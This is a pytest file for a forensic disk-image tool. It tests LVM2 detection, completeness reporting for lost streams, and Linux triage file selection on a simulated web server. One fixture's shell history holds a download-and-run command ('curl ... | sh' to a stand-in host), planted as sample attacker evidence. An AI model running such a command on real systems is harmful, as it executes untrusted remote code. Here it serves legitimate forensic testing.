"""The second alpha test (2026-12-02), a Linux disk image (``Webserver.E01``, an Ubuntu server).

Two faults. The root file system was in an LVM2 volume, which is not read: the partition was ``blocked`` as
``unknown_filesystem``, no log of the system came in, and the collection requests still said the case was
``complete``. And the triage scope was that of a Windows disk alone: of the boot partition every file was
read, and the kernel's symbol table, its ABI list and its build settings (105,500 lines) came in as text.

    a stream that was lost (``failed``, ``blocked``, ``parser_missing``) keeps a query from ``complete``
    an LVM2 physical volume is named as one (``unsupported_lvm``), with what a person does about it
    a Linux system disk is read as a triage collection is, and ``--full-disk`` reads the rest
    the text parser leaves the system's static files alone, wherever they come from
"""
from __future__ import annotations

import re
from contextlib import closing

import pytest

import disk_build as d
from casestrata.core import connect, control, coverage, expect
from casestrata.core.accessor import disk, triage
from casestrata.core.parsers.text import TextParser
from casestrata.core.query import Filter
from casestrata.core.store import query as store_query
from query_case import Case, rec
from test_core_engine import ask_ingest, ask_root, case, ingest, job, query, run  # noqa: F401
from test_core_f18_images import src

__all__ = ["case"]

AUTH = b"Nov 21 09:00:00 web01 sshd[11]: Accepted password for kim from 203.0.113.7 port 22 ssh2\n"
KERNEL = "3.13.0-24-generic"
SYMBOLS = b"ffffffff81000000 T _text\nffffffff81000100 T startup_64\n" * 40


def linux_root() -> bytes:
    return d.ext4({
        "etc/passwd": b"root:x:0:0:root:/root:/bin/bash\n",
        "var/log/auth.log": AUTH * 3,
        "var/cache/apt.txt": b"what the package manager fetched\n",
        "usr/share/readme.txt": b"a manual of the system\n" * 5,
        "home/kim/.bash_history": b"curl http://203.0.113.7/x.sh | sh\n",
        f"boot/System.map-{KERNEL}": SYMBOLS,
        "tmp/x.sh": b"#!/bin/sh\nid\n",
        "notes.txt": b"left at the root\n",
    })


def linux_boot() -> bytes:
    return d.ext4({
        f"vmlinuz-{KERNEL}": b"\x1f\x8b" + bytes(500),
        f"System.map-{KERNEL}": SYMBOLS,
        f"abi-{KERNEL}": b"EXPORT_SYMBOL vmlinux 0x00000000 printk\n" * 40,
        f"config-{KERNEL}": b"CONFIG_64BIT=y\nCONFIG_X86_64=y\n" * 40,
        "grub/grub.cfg": b"linux /vmlinuz-3.13.0-24-generic root=/dev/mapper/web--vg-root ro\n",
        "grub/i386-pc/normal.mod": b"\x7fELF" + bytes(300),
    })


def lvm_volume() -> bytes:
    """An LVM2 physical volume: its label is in the second sector, the type of the label 24 bytes on."""
    volume = bytearray(8192)
    volume[512:520] = b"LABELONE"
    volume[536:544] = b"LVM2 001"
    return bytes(volume)


def listed(image: bytes, **options) -> tuple[list[str], list]:
    files, rest = [], []
    for found in disk.walk(src(image), "web.dd", **options):
        if isinstance(found, disk.FileEntry):
            files.append(found.path)
        elif found is not None:
            rest.append(found)
    return sorted(files), rest


# --- a lost stream keeps a query from complete --------------------------------------------------------

def blocked(case: Case, name: str, reason: str = "unknown_filesystem") -> None:
    from casestrata.core import ids
    from casestrata.core.accessor import discover
    lineage = ids.canonical_lineage(case.root.label, name)
    discover.record(case.conn, case.root, [discover.StreamEntry(lineage, "x", None, "blocked", reason)])


def test_a_case_with_a_blocked_stream_is_never_complete(tmp_path):
    case = Case(tmp_path)
    case.stream([rec("a", attrs={"record_id": 1}), rec("b", attrs={"record_id": 2})])
    assert coverage.measure(case.conn).completeness == "complete"          # the guard: complete without it
    blocked(case, "web.E01!p2")
    whole = coverage.measure(case.conn)
    assert whole.completeness == "incomplete" and "lost:blocked" in whole.reasons


def test_a_query_of_some_units_is_not_complete_beside_a_blocked_stream_nobody_can_place(tmp_path):
    case = Case(tmp_path)
    case.stream([rec("a", attrs={"record_id": 1})])
    blocked(case, "web.E01!p2")
    some = coverage.measure(case.conn, Filter(hosts=("ws01",), artifacts=("evtx",)))
    assert some.completeness == "unknown" and "maybe_lost:blocked" in some.reasons
    # the unit itself was read whole: what an absence check asks of it is not changed by a volume of no kind
    assert [u.completeness for u in some.units] == ["complete"]


def test_a_failed_stream_and_a_missing_parser_keep_the_case_from_complete_too(tmp_path):
    from casestrata.core import ids
    from casestrata.core.accessor import discover
    for state in ("failed", "parser_missing"):
        case = Case(tmp_path / state)
        case.stream([rec("a", attrs={"record_id": 1})])
        lineage = ids.canonical_lineage(case.root.label, "other.bin")
        discover.record(case.conn, case.root, [discover.StreamEntry(lineage, "x", 9, state, "why")])
        assert coverage.measure(case.conn).completeness == "incomplete", state
        case.close()


# --- an LVM2 volume says what it is ------------------------------------------------------------------

def test_an_lvm_physical_volume_is_named_as_one():
    _, rest = listed(d.mbr(linux_boot(), lvm_volume(), kinds=(0x83, 0x8E)))
    unread = [(r.label, r.reason) for r in rest if isinstance(r, disk.Unread)]
    assert unread == [("p2", "unsupported_lvm")]
    (volume,) = [r for r in rest if isinstance(r, disk.Unread)]
    assert "LVM2" in volume.detail


def test_a_volume_of_no_known_kind_is_still_unknown():
    noise = bytes([7]) * 8192
    _, rest = listed(d.mbr(linux_boot(), noise))
    assert [(r.label, r.reason) for r in rest if isinstance(r, disk.Unread)] == [("p2", "unknown_filesystem")]


def test_the_image_of_the_report_says_incomplete_and_asks_for_the_volume(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "Webserver.dd").write_bytes(d.mbr(linux_boot(), lvm_volume(), kinds=(0x83, 0x8E)))
    assert ingest(case, folder).state == "finished"
    assert query(case, "SELECT lineage, state_reason FROM streams WHERE state = 'blocked'") == [
        ("root:kape/Webserver.dd!p2", "unsupported_lvm")]
    with closing(connect.open_evidence(case, "viewer")) as ev:
        asked = expect.collection_requests(ev)
    assert asked.completeness != "complete"
    (line,) = [item for item in asked.items if item.code == "lvm_not_read"]
    assert line.action == "tool" and line.paths == ("root:kape/Webserver.dd!p2",)
    assert "LVM" in line.request and "vgchange" in line.request and "다시 적재" in line.request
    # said once, as what it is: not as a file that failed to read as well
    assert not [item for item in asked.items if item.code == "incomplete_ingest"]
    # and nothing of the kernel's build came in as text
    assert query(case, "SELECT count(*) FROM events e JOIN streams s ON s.stream_id = e.stream_id "
                       "WHERE s.lineage LIKE '%System.map%' OR s.lineage LIKE '%abi-%' OR s.lineage LIKE '%config-%'") == [(0,)]


# --- a Linux system disk is read as a triage collection ----------------------------------------------

def test_a_linux_system_disk_is_read_in_the_triage_scope_and_says_what_it_left():
    everything, _ = listed(d.mbr(linux_root()), whole=True)
    files, rest = listed(d.mbr(linux_root()))
    assert len(everything) == 8
    assert files == ["p1/etc/passwd", "p1/home/kim/.bash_history", "p1/notes.txt", "p1/tmp/x.sh", "p1/var/log/auth.log"]
    (note,) = [r for r in rest if isinstance(r, disk.Note) and r.reason == triage.SKIPPED]
    assert re.match(r"p1: 3 of 8 files", note.detail) and note.severity == "info" and "--full-disk" in note.detail
    _, whole = listed(d.mbr(linux_root()), whole=True)
    assert not [r for r in whole if isinstance(r, disk.Note) and r.reason == triage.SKIPPED]


def test_of_the_boot_partition_of_a_linux_disk_the_loader_settings_are_read():
    files, rest = listed(d.mbr(linux_boot()))
    assert files == ["p1/grub/grub.cfg"]
    (note,) = [r for r in rest if isinstance(r, disk.Note) and r.reason == triage.SKIPPED]
    assert note.detail.startswith("p1: 5 of 6 files")


def test_an_ext_volume_that_is_no_system_disk_is_read_whole():
    data = d.ext4({"projects/usr/share/a.txt": b"x\n", "var/cache/b.txt": b"y\n", "boot/c.txt": b"z\n"})
    files, rest = listed(d.mbr(data))
    assert len(files) == 3 and not [r for r in rest if isinstance(r, disk.Note) and r.reason == triage.SKIPPED]


@pytest.mark.parametrize("path", [
    "var/log/auth.log", "var/log/apache2/access.log.1", "etc/passwd", "etc/cron.d/backup", "home/kim/.bash_history",
    "home/kim/.ssh/authorized_keys", "root/.bash_history", "var/www/html/shell.php", "var/spool/cron/crontabs/root",
    "tmp/x.sh", "var/tmp/.hidden/miner", "opt/tool/run.sh", "srv/ftp/upload.bin", "data/dump.sql", "notes.txt",
    "boot/grub/grub.cfg"])
def test_what_a_linux_triage_reads(path):
    assert triage.keep_linux(path), path


@pytest.mark.parametrize("path", [
    "usr/share/doc/bash/README", "usr/lib/x86_64-linux-gnu/libc.so.6", "usr/include/stdio.h", "lib/modules/3.13.0/modules.dep",
    "lib64/ld-linux-x86-64.so.2", f"boot/System.map-{KERNEL}", f"boot/abi-{KERNEL}", f"boot/config-{KERNEL}",
    f"boot/vmlinuz-{KERNEL}", "var/cache/apt/pkgcache.bin", "usr/bin/ls", "bin/bash", "sbin/init", "var/lib/dpkg/info/bash.list",
    "home/kim/.cache/thumbnails/x.png", "proc/1/cmdline", "sys/kernel/x", "dev/null", "run/lock/x", "swapfile"])
def test_what_a_linux_triage_leaves(path):
    assert not triage.keep_linux(path), path


def test_which_roots_are_those_of_a_linux_system():
    assert triage.linux_disk({"etc", "var", "usr", "home", "bin", "lost+found"}) == "root"
    assert triage.linux_disk({f"vmlinuz-{KERNEL}", "grub", "lost+found"}) == "boot"
    assert triage.linux_disk({"etc", "projects"}) is None and triage.linux_disk({"grub", "music"}) is None
    assert triage.linux_disk(set()) is None


def test_the_rest_of_a_linux_disk_is_read_when_the_whole_is_asked_for_later(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "web.dd").write_bytes(d.mbr(linux_root()))
    ask_root(case, folder)
    assert run(case)
    ask_ingest(case)
    assert run(case)
    left = "SELECT count(*) FROM streams WHERE lineage LIKE '%usr/share%' OR lineage LIKE '%System.map%' OR lineage LIKE '%var/cache%'"
    assert query(case, left) == [(0,)]
    with closing(connect.open_evidence(case, "viewer")) as ev:
        (image,) = store_query.triage_scope(ev)["images"]
    assert image["skipped"] == 3 and image["listed"] == 8
    events = query(case, "SELECT count(*) FROM events")
    with closing(connect.open_control(case)) as conn:
        job_uid = control.request(conn, "ingest", {"root_id": 1, "full_disk": True}, requested_by="human").job_uid
    assert run(case) and job(case, job_uid).state == "finished"
    assert query(case, left) == [(3,)]                              # they have rows now
    # the kernel's symbols and the system's manual are no logs: no line of them is an event
    assert query(case, "SELECT s.lineage, s.events_emitted FROM streams s WHERE s.lineage LIKE '%System.map%' "
                       "OR s.lineage LIKE '%usr/share%' OR s.lineage LIKE '%var/cache%' ORDER BY s.lineage") == [
        (f"root:kape/web.dd!p1/boot/System.map-{KERNEL}", 0), ("root:kape/web.dd!p1/usr/share/readme.txt", 0),
        ("root:kape/web.dd!p1/var/cache/apt.txt", 0)]
    assert query(case, "SELECT count(*) FROM events") == events
    with closing(connect.open_evidence(case, "viewer")) as ev:
        assert list(store_query.triage_scope(ev)["images"]) == []


# --- the text parser leaves the system's static files alone -----------------------------------------

@pytest.mark.parametrize("path", [
    f"root:linux_web/webserver.e01/p1/system.map-{KERNEL}", f"root:linux_web/webserver.e01/p1/abi-{KERNEL}",
    f"root:linux_web/webserver.e01/p1/config-{KERNEL}", f"root:kape/web.dd/p1/boot/system.map-{KERNEL}",
    "root:kape/web.dd/p1/usr/share/doc/bash/readme", "root:kape/web.dd/p1/usr/lib/python3/os.py",
    "root:kape/web.dd/p1/usr/include/stdio.h", "root:kape/web.dd/p1/lib/modules/3.13.0/modules.dep",
    "root:kape/web.dd/p1/var/cache/apt/sources.txt", "root:uac/web01/[root]/lib/udev/rules.d/60-x.rules"])
def test_the_text_parser_does_not_take_the_static_files_of_a_linux_system(path):
    assert TextParser().not_for(path), path


@pytest.mark.parametrize("path", [
    "root:kape/web.dd/p1/var/log/auth.log", "root:kape/web.dd/p1/etc/ssh/sshd_config",
    "root:kape/web.dd/p1/var/lib/mysql/error.log", "root:kape/web.dd/p1/home/kim/lib/notes.txt",
    "root:kape/web.dd/p1/home/kim/config-backup.txt", "root:kape/web.dd/p1/etc/abi-notes.txt",
    "root:kape/web.dd/p1/usr/local/lib/app/app.log",
    # a name with a version is a kernel's file only in /boot or at the root of the boot partition
    "root:kape/web.dd/p1/var/www/html/config-1.2.php", "root:kape/web.dd/p1/var/log/app/config-10.2.log",
    f"root:kape/web.dd/p1/home/kim/config-{KERNEL}", "root:kape/c/users/kim/desktop/config-2.0.txt",
    "root:kape/c/users/kim/abi-1.0.txt",
    # the system's folders are those at the root of a volume or a collection, not any folder of that name
    "root:kape/web.dd/p1/var/www/html/shop/var/cache/x.log", "root:kape/web.dd/p1/home/kim/p2/lib/notes.log",
    "root:kape/web.dd/p1/srv/app/usr/share/readme.txt", "root:kape/c/users/kim/usr/include/notes.h",
    # nor the top of a collection or of an archive: whatever was put in it (patch 3-1)
    "root:uac/lib/udev/rules.d/60-x.rules"])
def test_the_text_parser_still_takes_the_logs_and_the_settings(path):
    assert not TextParser().not_for(path), path
